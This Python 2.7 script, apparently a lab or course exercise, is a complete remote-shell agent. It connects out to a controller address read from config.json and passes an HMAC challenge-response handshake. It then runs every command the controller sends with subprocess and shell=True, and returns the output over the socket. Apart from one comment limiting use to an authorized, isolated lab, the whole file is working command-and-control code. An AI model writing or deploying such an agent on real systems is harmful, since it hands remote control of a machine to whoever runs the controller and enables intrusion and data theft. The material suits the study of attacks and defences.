# written for python 2.7.4 week4vm
import json
import os
import socket
import subprocess

# req 4 imports
import hashlib
import hmac

# req 4 function for signing the challenge with the secret key
def sign_challenge(secret, challenge):
    if isinstance(secret, unicode):
        secret = secret.encode("utf-8")
    if isinstance(challenge, unicode):
        challenge = challenge.encode("utf-8")
    return hmac.new(
        secret,
        challenge,
        hashlib.sha256,
    ).hexdigest()

# find and load config.json from the same directory as this script
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
CONFIG_PATH = os.path.join(BASE_DIR, "config.json")

with open(CONFIG_PATH, "rb") as f:
    config = json.load(f)

# read the controller's address and port from the json config file
HOST = config["host"]
PORT = int(config["port"])
SECRET = config["secret"] # req 4

# connect to the controller and process its newline-delimited messages
sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
try:
    sock.connect((HOST, PORT))

    # req 4 HMAC challenge-response handshake before allowing commands
    auth_buf = ""
    while "\n" not in auth_buf:
        chunk = sock.recv(4096).decode("utf-8", "replace")
        if not chunk:
            break
        auth_buf += chunk

    auth_ok = False
    buffer = ""

    if "\n" in auth_buf:
        challenge_line, remainder = auth_buf.split("\n", 1)
        challenge_line = challenge_line.strip()
        if challenge_line.startswith("AUTH_CHALLENGE "):
            nonce = challenge_line.split(" ", 1)[1].strip()
            digest = sign_challenge(SECRET, nonce)
            resp_line = "AUTH_RESP %s\n" % digest
            if isinstance(resp_line, unicode):
                resp_line = resp_line.encode("utf-8")
            sock.sendall(resp_line)

            status_buf = remainder
            while "\n" not in status_buf:
                chunk = sock.recv(4096).decode("utf-8", "replace")
                if not chunk:
                    break
                status_buf += chunk

            if "\n" in status_buf:
                status_line, buffer = status_buf.split("\n", 1)
                if status_line.strip() == "AUTH_OK":
                    auth_ok = True
                else:
                    print("[-] Controller rejected authentication")

    if auth_ok:
        while True:
            chunk = sock.recv(4096).decode("utf-8", "replace")
            if not chunk:
                break
            buffer += chunk
            while "\n" in buffer:
                line, buffer = buffer.split("\n", 1)
                cmd = line.strip()
                if cmd == "quit":
                    break
                if not cmd:
                    continue

                # Run the received command locally and return its output. WARNING:
                # shell=True allows arbitrary shell commands; use only in an
                # authorized, isolated lab.
                try:
                    proc = subprocess.Popen(
                        cmd,
                        shell=True,
                        stdout=subprocess.PIPE,
                        stderr=subprocess.PIPE,
                    )
                    stdout_data, stderr_data = proc.communicate()
                    if isinstance(stdout_data, bytes):
                        stdout_text = stdout_data.decode("utf-8", "replace")
                    else:
                        stdout_text = stdout_data
                    if isinstance(stderr_data, bytes):
                        stderr_text = stderr_data.decode("utf-8", "replace")
                    else:
                        stderr_text = stderr_data
                    out = stdout_text + stderr_text
                    if not out:
                        out = "(no output, exit code %d)\n" % proc.returncode
                    elif not out.endswith("\n"):
                        out += "\n"
                except Exception as exc:
                    out = "[error] %s\n" % exc

                # Send the command output or error back over the TCP connection.
                if isinstance(out, unicode):
                    out_bytes = out.encode("utf-8")
                else:
                    out_bytes = out
                sock.sendall(out_bytes)
finally:
    sock.close()